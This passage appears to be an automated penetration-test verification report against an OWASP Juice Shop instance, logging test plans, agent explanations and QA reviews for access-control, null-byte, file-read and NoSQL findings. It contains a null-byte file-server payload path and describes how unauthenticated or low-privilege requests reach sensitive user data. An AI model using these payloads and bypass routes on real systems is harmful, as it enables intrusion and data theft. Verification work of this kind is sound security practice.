QA interpretation from review 1. Step 1 (observed). Tool refused /ftp/verifier-marker.txt%00.md as an ambiguous encoded separator, blocking the primary null-byte payload.
QA interpretation from review 1. Step 2 (observed). Tool refused a raw null byte in the path as an unparseable URL, confirming the direct literal-byte route is also blocked.
QA interpretation from review 1. Step 3 (open). Source read confirms the vulnerable verify() logic (allowlist check before cutOffPoisonNullByte truncation) but does not establish that the http layer or routing will ever deliver a null byte to params.file at runtime.
QA interpretation from review 2. Step 1 (observed). http_request tool refused a percent-encoded null byte (%00) in the path as an out-of-scope ambiguous encoded separator, before reaching the target.
QA interpretation from review 2. Step 2 (observed). http_request tool also refused a literal raw null byte in the path as an unparseable URL, confirming no in-scope request construction can deliver the required 0x00 byte.
QA interpretation from review 2. Step 3 (observed). Source read of routes/fileServer.ts confirms the extension allowlist check (line 26) runs before cutOffPoisonNullByte truncation (line 27) and sendFile (line 32), matching the claimed vulnerable ordering.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-096"></a>
<details>
<summary>T-096: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source confirms the vulnerable sink at routes/dataErasure.ts:107 (weak substring blacklist on req.body.layout used as render layout, gated by utils.isChallengeEnabled(challenges.lfrChallenge)). However, attempts to send the required POST to /dataerasure (and /dataerasure/) with a layout traversal payload were refused by the controller as not matching an allowed/evidenced route, and derive_request also refused because no prior POST to that path exists in the record. A POST to '/' (not the vulnerable route) returned the normal index page, which does not exercise the sink. No prerequisite check confirmed whether the lfrChallenge gate is enabled, and no successful write to the actual vulnerable endpoint was permitted within the remaining budget, so the marker file could not be retrieved through this sink.
```

**Other observations** (not verified)

```text
routes/dataErasure.ts:104-107 contains req.body.layout resolved via path.resolve and passed to res.render with only a substring blacklist (ftp, ctf.key, encryptionkeys), gated behind challenges.lfrChallenge being enabled
Controller refused POST attempts to /dataerasure and /dataerasure/ as not matching an operator-declared allowed resource (only 'POST /' was permitted), preventing a runtime test of the sink
A POST to '/' returned the normal index page (status 200, title OWASP Juice Shop) and did not reflect any layout-derived content, so it does not demonstrate the vulnerability
Prerequisite read: GET /dataerasure, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 1 (observed). Source confirms the sink: req.body.layout resolved and used as render layout, guarded only by a substring blacklist, gated behind isChallengeEnabled(lfrChallenge).
QA interpretation from review 1. Step 11 (open). derive_request for POST /dataerasure was refused for lack of prior recorded evidence at that exact mounted path, leaving the real sink unexercised.
QA interpretation from review 1. Step 7 (observed). The only successful POST reached '/' (SPA index), not the dataErasure router, so it does not exercise the sink.

The sink is gated by utils.isChallengeEnabled(challenges.lfrChallenge) (step 1, line ~104). The test never invoked check_prerequisite to determine whether this challenge/feature flag is active in the running deployment. Without that, it's unclear whether the vulnerable branch is even reachable regardless of routing issues, and the verdict's rationale omits this as a distinct, checkable gap.
Follow-up question: Can check_prerequisite be used to confirm whether challenges.lfrChallenge (or the equivalent application-level feature flag) is enabled in this running instance, independent of the routing refusal?

All attempts to POST to /dataerasure or /dataerasure/ were refused by tooling as not matching the operator-declared resource (only 'POST /' allowed), and derive_request was refused for lack of prior recorded evidence of that exact path. This leaves the actual sink at routes/dataErasure.ts:107 unexercised; the one successful POST (step 7) hit '/' which serves the SPA index, not the dataErasure router at all.
Follow-up question: Is there a correctly scoped route declaration (e.g. 'POST /dataerasure') that would let the test agent exercise the actual mounted path shown in server.ts:694, rather than being restricted to the router's internal relative path 'POST /'?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-049"></a>
<details>
<summary>T-049: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-062"></a>
<details>
<summary>T-062: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Products/:id
  hypothesis: PUT /api/Products/:id lacks an auth guard, so an unauthenticated request can change a product created
    by account-1, proving missing access control.
```

**Test agent's explanation** (not proof)

```text
Account-1 created product 57 with marker vrfbfeaeb924afce441 (step2), confirmed via GET (step3). An unauthenticated PUT /api/Products/57 request changed description to second_marker vrfbfeaeb924afce441 without any credentials (step4), and account-1's subsequent GET shows the change persisted (step5). This proves PUT /api/Products/:id has no access control: any anonymous caller can modify another user's product.
```

**Other observations** (not verified)

```text
POST and DELETE on /api/Products appear properly guarded based on prior survey context; only PUT lacked the middleware.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). account-1 created product 57 with a unique marker, establishing ownership context.
QA interpretation from review 1. Step 4 (observed). An unauthenticated PUT to /api/Products/57 changed the description to a second marker, with no credentials sent, confirming no auth guard on PUT.
QA interpretation from review 1. Step 5 (observed). account-1's subsequent GET shows the unauthenticated change persisted, confirming the write was real and not rejected server-side.
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-062-31b4a416592c2cc6-unauthenticated-product-update-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-098"></a>
<details>
<summary>T-098: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/memories
  hypothesis: GET /rest/memories lacks auth middleware; an unauthenticated caller receives the same joined memory+user
    data as a signed-in account, exposing uploader user attributes without authorization.
```

**Test agent's explanation** (not proof)

```text
GET /rest/memories returned identical 200 responses (length 6183) both for signed-in account-1 and for unauthenticated requests, while a random adjacent path without credentials returned a 500, confirming the endpoint lacks authorization and exposes joined memory+user data to anonymous callers.
```

**Other observations** (not verified)

```text
UserModel serialization fields were not individually inspected but the full 6183-byte joined payload was equally accessible without authentication.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Signed-in account-1 GET /rest/memories returns 200 with length 6183.
QA interpretation from review 1. Step 3 (observed). Unauthenticated GET /rest/memories returns identical 200/length 6183, with body showing joined memory records including full User objects (email, deluxeToken, totpSecret, lastLoginIp) for other users.
QA interpretation from review 1. Step 4 (observed). Unauthenticated request to an unrelated random path returns 500, serving as a control showing the server does differentiate valid vs invalid routes, supporting that the 200 on /rest/memories is a genuine unauthenticated success rather than a generic fallback.
```

#### Evidence review

Clear after 2 of 2 correction rounds and 3 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-098-memories-endpoint-exposes-joined-user-records-http-2.png`, `evidence/T-098-memories-endpoint-exposes-joined-user-records-http-3.png`, `evidence/T-098-memories-endpoint-exposes-joined-user-records-http-4.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-111"></a>
<details>
<summary>T-111: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/authentication-details
  hypothesis: A non-admin authenticated user (account-1) can access the full user list via GET /rest/user/authentication-details,
    which should require admin-only privileges.
```

**Test agent's explanation** (not proof)

```text
account-1 and account-2, both normal non-admin authenticated users, received an identical 200 response (length 8953) to GET /rest/user/authentication-details as admin-1 did, while an unauthenticated request was rejected with 401 and a random adjacent path returned a 500. This matches the cross-identity-contrast pattern: non-admin users get the same privileged data as admin, proving the missing role check at server.ts:638.
```

**Other observations** (not verified)

```text
Endpoint only checks that a valid session exists (isAuthorized), not the caller's role, exposing all users' email, role, and last login data to any authenticated user.
```

#### Technical QA

stopped. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical QA stopped: invalid, unavailable or refused response.
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-111-eaf926c9c5409133-user-list-endpoint-lacks-a-role-check-http-2.png`, `evidence/T-111-eaf926c9c5409133-user-list-endpoint-lacks-a-role-check-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-118"></a>
<details>
<summary>T-118: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Users
  hypothesis: Any authenticated normal account can call GET /api/Users and receive the full user list, same as a
    privileged account would.
```

**Test agent's explanation** (not proof)

```text
A normal account (account-1, account-2) received an identical response (length 6911) to GET /api/Users as the privileged admin-1 account, proving the user list is exposed to any authenticated caller regardless of role. Without credentials the request was rejected with 401, and a random path returned 500, confirming the match is specific to the real endpoint and not a generic response.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). admin-1 received 200 with length 6911 for GET /api/Users.
QA interpretation from review 1. Step 3 (observed). account-1 (non-privileged) received identical 200/length 6911 response for GET /api/Users, matching admin-1.
QA interpretation from review 1. Step 4 (observed). account-2 (non-privileged) also received identical 200/length 6911 response, reinforcing that any authenticated role gets the same data.
QA interpretation from review 1. Step 5 (observed). Unauthenticated request to the same path returned 401, showing the match is not a generic/default response and the comparison is specific to the authenticated endpoint.
```

#### Evidence review

Needs-attention after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-118-user-list-exposed-to-any-authenticated-caller-http-2.png`.

```text
The remaining issues concern what the Verifier renders itself; the test agent cannot change them, so no correction round was started.

Open issues:
- T-118: The test agent's summary sentence is truncated mid-word ('...specific to the real endp…') rather than completing the thought, leaving the reader without the full explanation of how the control requests support the conclusion.
```

</details>

<a id="details-t-064"></a>
<details>
<summary>T-064: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: declare an access-control plan using an operator-supplied test resource. Agent's claim: server.ts:679 registers POST /rest/web3/submitKey via checkKeys() with no authentication middleware (read_source steps 2-4 confirm no isAuthorized/denyAll wrapper). Runtime test shows an anonymous request (step 5) and an authenticated account-1 request (step 7) to the same route with identical body produce byte-identical responses (same body_sha256, status 401, identical message/status object), demonstrating the sensitive state-changing handler (which can flip challenges.nftUnlockChallenge.solved) is reachable without any credential and treats anonymous and authenticated callers identically. This matches the cross-identity-contrast proof: access without credentials gets an account's identical answer, confirming the route requires no signed-in session despite being a state-changing operation on a sensitive resource.
```

**Other observations** (not verified)

```text
The handler's success branch (correct private key) was not exercised; only the failure branch was compared, but it already proves identical, credential-independent handling of the sensitive route.
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). Anonymous POST to /rest/web3/submitKey with a wrong key reaches checkKeys() handler and returns 401 with a specific failure message, confirming the route has no blocking auth middleware for the failure path.
QA interpretation from review 1. Step 7 (observed). Authenticated account-1 request with identical body produced a byte-identical response to the anonymous request, showing the handler does not differentiate by auth status for this failure branch.
QA interpretation from review 1. Step 9 (open). The required access-control plan_test for a write-style resource was refused by the harness (needs an operator-supplied matching resource), leaving the formal proof-contract step for this finding incomplete.
QA interpretation from review 2. Step 5 (observed). Anonymous POST to /rest/web3/submitKey with a wrong key returns 401 with the generic 'non-Ethereum private key' message, confirming the route is reachable without authentication.
QA interpretation from review 2. Step 7 (observed). Authenticated account-1 POST with the identical wrong key produces a byte-identical response, showing no differential handling between anonymous and authenticated callers for the failure path.
QA interpretation from review 2. Step 4 (observed). Source of checkKeys() shows a success branch that calls solveIf on nftUnlockChallenge and sets solved=true when privateKey matches, which was never exercised by any test request.
QA interpretation from review 2. Step 9 (open). plan_test for the required access-control plan was refused twice (steps 9-10) because no operator-supplied test resource was available, leaving the proof_contract's mandated plan step unmet and the confirmed-claim unsupported.

The proposed verdict is 'inconclusive' yet proof.claimed='confirmed' and the rationale text asserts the test 'confirms' the finding. proof_feedback at step 8 marked the submission insufficient and the required access-control plan_test (steps 9-10) was refused twice because no operator-supplied test resource was ever obtained. No budget remains to resolve this contradiction, so the record should be read as an incomplete proof, not a confirmed access-control bypass.
Follow-up question: N/A - no remaining steps/rounds; flagging for the record.

Steps 5 and 7 only sent a deliberately wrong privateKey, so both the anonymous and account-1 requests hit the identical failure branch (401) of checkKeys(). This establishes the route is reachable and returns identical responses to anonymous and authenticated callers for that one failure path, but never exercises the success branch that actually flips challenges.nftUnlockChallenge.solved (the state change the brief is about).
Follow-up question: N/A - no remaining steps/rounds; flagging for the record.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-094"></a>
<details>
<summary>T-094: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/authentication-details
  hypothesis: A normal customer account receives the full user list including other accounts' data, which should
    require admin privileges or no credentials should see it at all.
```

**Test agent's explanation** (not proof)

```text
The endpoint requires authentication (401 without credentials, step 3), which differs from the account's 200 response (step 2), so the required cross-identity-contrast proof (identical answer without credentials) cannot be established. The finding's actual claim - that a low-privileged customer sees admin-level full user data - would need a signed_in-vs-reference(admin) comparison, but the tool refused that plan configuration for this proof method (step 6), leaving no permitted mechanism to establish the privileged-only exposure. No further evidenced route or test_resource is available within the allowed proof methods to confirm or refute the finding.
```

**Other observations** (not verified)

```text
Experiment without proof: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical
```

#### Technical QA

stopped. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical QA stopped: invalid, unavailable or refused response.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-115"></a>
<details>
<summary>T-115: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/track-order/:id
  hypothesis: Order tracking returns another customer's order without ownership check
```

**Test agent's explanation** (not proof)

```text
The existing-record proof for T-115 requires each normal account to have at least one known order to test ownership checks on /rest/track-order/:id. Both account-1 and account-2 /rest/order-history calls returned empty order lists (steps 5 and 7), so no concrete orderId exists for either account to use in the cross-identity-contrast test. The finding declares only the track-order route itself, with no evidenced order-creation route in scope for this finding, so there is no way to obtain a legitimate orderId for either test account without going outside the finding's declared/evidenced routes. This is a missing prerequisite (no test resource), not a negative result: we cannot confirm or refute the ownership-check bypass without an order record to attempt to read cross-account.
```

**Other observations** (not verified)

```text
routes/trackOrder.ts:18 confirms the query filters only on orderId via a NoSQL $where clause with no caller/session check, consistent with the finding's description
Both account-1 and account-2 have empty order histories (steps 5, 7), leaving no known orderId to use for the cross-account read comparison
No order-creation route was found/evidenced for this finding to prepare a test resource
Prerequisite read: GET /rest/orders, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). account-1's /rest/order-history returned an empty order list, so no known orderId exists for this account to use as the 'existing' cross-account read target.
QA interpretation from review 1. Step 7 (observed). account-2's /rest/order-history likewise returned an empty order list, confirming neither identity has a pre-existing order record available for the ownership-bypass contrast test.
QA interpretation from review 1. Step 6 (observed). Source read confirms the route builds a raw NoSQL $where query solely on the submitted id with no owner/session check, matching the declared vulnerability mechanism, but this alone does not establish runtime reachability without a real orderId.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-116"></a>
<details>
<summary>T-116: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Recycles/:id
  hypothesis: Any caller can read another account's Recycle record by id via GET /api/Recycles/:id, since the handler
    does not filter by owner.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: the owner's read does not show the marker. Agent's claim: account-1 created Recycle record id=10 (step2). GET /api/Recycles/10 as account-1 (step3), unauthenticated (step4), and as account-2 (step5) all returned byte-identical data including UserId:1 and AddressId:1, proving the endpoint performs no ownership check and leaks another user's record to any caller including no credentials at all.
```

**Other observations** (not verified)

```text
The marker could not be stored since Recycles model/create endpoint has no free-text field to carry it (comment is not a persisted model field); the cross-identity identical-response comparison across owner/unauthenticated/other-account still demonstrates the access-control break.
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 2 (observed). account-1 created a Recycle record (id=10) with UserId:1, AddressId:1, but the response does not echo the 'comment' marker field.
QA interpretation from review 1. Step 3 (open). Owner's read of id=10 returns the same data but does not show the marker, so the link between the created record and the read record is not confirmed by content.
QA interpretation from review 1. Step 4 (observed). Unauthenticated GET /api/Recycles/10 returned byte-identical data to the owner's read, consistent with no ownership check, but same marker-confirmation gap applies.
QA interpretation from review 1. Step 5 (observed). account-2 GET /api/Recycles/10 also returned the identical record, again without marker confirmation.

The Recycle model/response never echoes the 'comment' field carrying the marker vrf00ac276ab7a40c79 in any of steps 2-5. Without the marker appearing in the data, there is no way to confirm that record id=10 returned on reads actually corresponds to the record account-1 just created versus some pre-existing/fixed-seed record with the same id that happens to have UserId:1, AddressId:1. The access-control conclusion rests on an unverified identity link between the write and the subsequent reads.
Follow-up question: Can the test re-run the creation using a field that is actually persisted and echoed back in GET responses (e.g. check the Recycle model schema for a free-text field that is returned), or otherwise demonstrate that the comment/marker value is stored and retrievable, so the read responses can be tied unambiguously to the record created in step 2?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-120"></a>
<details>
<summary>T-120: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /api/Complaints
  hypothesis: GET /api/Complaints returns all users' complaints, not filtered by caller; account-1 should create
    a complaint with marker and see it, but account-2 and unauthenticated should not see account-1's data correctly
    per ownership rules.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
Own test record: created with POST /api/Complaints, declared in server.ts, a request outside this finding's file (VER-008).
Derived request: POST /api/Complaints, resolved from the source for the write the agent sends or names. Reason: server.ts:412 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (observed). account-1's complaint creation returns UserId:null, indicating the record is not associated with the creator's identity.
QA interpretation from review 1. Step 7 (open). account-2 can read all complaints, but since no record is tied to account-1's UserId, this does not establish violation of a per-owner read restriction, only that complaints lack per-user filtering generally.
QA interpretation from review 2. Step 4 (open). Account-1's created complaint stored with UserId:null, not tied to account-1's identity, undermining ownership-based comparison.
QA interpretation from review 2. Step 7 (open). Account-2 reads the same list including id:1 (UserId:3, a third untested user) and id:2 (UserId null) — neither is a record demonstrably owned by account-1.

The marker complaint account-1 created (step 4) was stored with UserId:null, not account-1's own id, and the other visible complaint (id:1) belongs to a third, untested user (UserId:3). Because /api/Complaints lacks appendUserId, the test never produced a record whose UserId equals account-1 that account-2 then read. The observed leak is of an unowned (null) record and a third party's record, not a demonstrated cross-user leak of account-1's own data to account-2, so the assumed ownership restriction is not shown to be violated for the tested identities.
Follow-up question: Can you produce or identify a complaint record whose UserId is actually account-1's user id, and show account-2 can read it via GET /api/Complaints, to confirm the leak crosses a real identity-bound ownership boundary rather than exposing unowned/third-party records?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-122"></a>
<details>
<summary>T-122: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /metrics
  hypothesis: The /metrics endpoint returns the same Prometheus data to unauthenticated callers as to a signed-in
    account, confirming missing auth check.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource. Agent's claim: GET /metrics returns HTTP 200 with the full Prometheus metrics body (request counts, upload counters, challenge statistics families) identically structured for an unauthenticated caller (step 5), account-1 (step 3), account-2 (step 4), and admin-1 (step 2). The endpoint is a live metrics scrape so byte-for-byte equality of counter values across sequential requests is not possible by design, but the metric family set, HELP/TYPE declarations, and overall structure are the same regardless of identity, and no distinct unauthenticated-only content (e.g., a 401/403) was ever returned. This shows the route performs no authentication or role check: any caller, including one with no credentials at all, obtains the same operational metrics data that a privileged admin account obtains. The random-path control (step 6) returned a different, unrelated 200 (9984 bytes, different content) confirming /metrics is a distinct, intentionally-registered route rather than a generic catch-all, and that the identical structural response at /metrics specifically is due to the missing auth check on that route.
```

**Other observations** (not verified)

```text
Exact byte-identical comparison is unsatisfiable for this endpoint because Prometheus counters update between scrapes (http_requests_count, startup duration gauges, etc.); structural/content-family equivalence was used instead as the practical measure of identical access.
No negative control against a known-guarded route was executed in this run; the random-path control (step 6) served as the only contrast, showing /metrics is a specific registered route distinct from catch-all behavior.
Experiment without proof: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). Unauthenticated GET /metrics returned HTTP 200 with full Prometheus metrics body (26376 bytes), matching the same metric families seen in admin-1/account-1/account-2 responses.
QA interpretation from review 1. Step 7 (open). The proof system rejected the result because bodies were not byte-identical across identities, since live counters change per request; this leaves open whether an exact-match criterion is achievable at all for this endpoint, rather than indicating the access-control hypothesis is false.
QA interpretation from review 2. Step 5 (observed). Unauthenticated GET /metrics returned HTTP 200 with the full Prometheus body (HELP/TYPE declarations, http_requests_count, file upload counters, LLM token counters), length 26376 bytes, closely matching the 26374-26401 byte lengths returned to admin-1, account-1 and account-2, indicating no distinct unauthenticated-only restriction.
QA interpretation from review 2. Step 6 (open). A random unmapped path returned a different 200 with unrelated content (9984 bytes), showing /metrics is a specific registered route, but no actual protected route was queried unauthenticated to demonstrate the expected 401/403 contrast referenced in negative_controls.

The negative_controls plan called for confirming a guarded route returns 401/403 unauthenticated as contrast to /metrics returning 200, but across all 11 recorded steps no actual protected route (e.g. /rest/order-history) was ever queried without credentials. This control was requested again in round 1 feedback and still was not executed before the correction-round budget was exhausted.
Follow-up question: Within remaining budget, issue one GET without credentials to a known-authenticated route (e.g. /rest/order-history or /rest/baskets/1) to show it returns 401/403, establishing the contrast that /metrics's 200-with-full-body response is anomalous rather than a platform-wide behavior.

The proof contract's byte-identical comparison requirement is structurally unsatisfiable for /metrics because it serves live, continuously-changing counters regardless of auth enforcement. Step 5's visible unauthenticated body shows full metric families with status 200 and length closely matching admin/account responses (26374-26401 bytes), strong structural evidence of no auth gate, but strict byte-equality cannot register this as 'identical' by design.
Follow-up question: Can the verdict be based on structural equivalence (same HELP/TYPE metric family declarations and comparable response length) between the anonymous and privileged responses, rather than requiring byte-for-byte identity that a live-metrics endpoint can never produce?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-123"></a>
<details>
<summary>T-123: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /metrics
  hypothesis: /metrics exposes operational data without any auth guard; unauthenticated requests should get the
    same response as an authenticated account.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: GET /metrics returns 200 for admin-1, account-1, account-2 and unauthenticated requests alike, all exposing the same Prometheus metric set (counters, gauges for uploads, HTTP status counts, startup durations) with no auth guard rejecting any role. This is consistent with the finding: no authentication check exists on /metrics. However the required cross-identity-contrast proof mechanism demands a byte-identical response between the unauthenticated request and the privileged account's response; since /metrics counters (http_requests_count, startup durations) change between requests due to live traffic, no two captures can be exactly identical, and no test_resources entry with an anonymous_only marker was configured to work around this. The automated proof check therefore could not certify equality even though the status codes, content structure, and metric families observed across all four identities (steps 2-6) are the same and access was granted without any credential in every case. This is a tooling/proof-mechanism limitation rather than evidence against the vulnerability, but it means the proof requirement is not met within the available budget. Earlier proof attempt was not accepted: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
```

**Other observations** (not verified)

```text
Experiment without proof: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). Unauthenticated GET /metrics returned 200 with full Prometheus metric set (http_requests_count, startup durations, upload counters) — same metric families as authenticated roles.
QA interpretation from review 1. Step 2 (observed). admin-1 GET /metrics returned 200 with same metric families/length magnitude as account-1, account-2, and unauthenticated requests, indicating no role-based gating.
QA interpretation from review 1. Step 10 (open). Automated proof mechanism could not certify byte-identical equality between admin and anonymous responses because live counters (http_requests_count) change between requests; this is an inherent property of a metrics endpoint, not evidence of an auth check.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-114"></a>
<details>
<summary>T-114: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding requires two accounts whose e-mail addresses collide after vowel-masking so that POST /rest/user/data-export for one account returns the other's orders. The two available pre-existing identities (account-1: jim@juice-sh.op, account-2: bender@juice-sh.op) do not collide (checked in step 6: masks j*m@j**c*-sh.*p vs b*nd*r@j**c*-sh.*p differ). Registering a new account via POST /api/Users with a crafted colliding e-mail (e.g. jam@jeoce-sh.ip, which masks identically to jim@juice-sh.op) is theoretically possible, but the available tooling only supports authenticating as the fixed roles account-1, account-2 and admin-1; there is no mechanism in this session to log in as or send the data-export request as a newly self-registered account, so the second half of the cross-identity-contrast test (sending the request as the colliding account and observing account-1's orders) cannot be executed. This is a missing capability/prerequisite, not a negative result: the source code at dataExport.ts:33 does show the masked-email lookup (ordersCollection.find({email: updatedEmail})) which is consistent with the described weakness, but runtime proof across two colliding identities could not be obtained.
```

**Other observations** (not verified)

```text
Source at routes/dataExport.ts:33 confirms orders are looked up by vowel-masked email with no uniqueness check (consistent with the finding).
Existing test identities account-1 and account-2 do not have colliding masked e-mails, so no collision could be demonstrated between them.
A new account with a colliding e-mail could be registered via POST /api/Users (server.ts:438), but no tool/role mechanism exists to authenticate the test session as that newly created account to complete the cross-identity read.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Runtime prerequisite account-1 (jim@juice-sh.op) and account-2 (bender@juice-sh.op) masked e-mails (vowels replaced by *) must be identical for the collision vulnerability to be testable between these two existing accounts: not-observed (recorded steps [4, 5]).
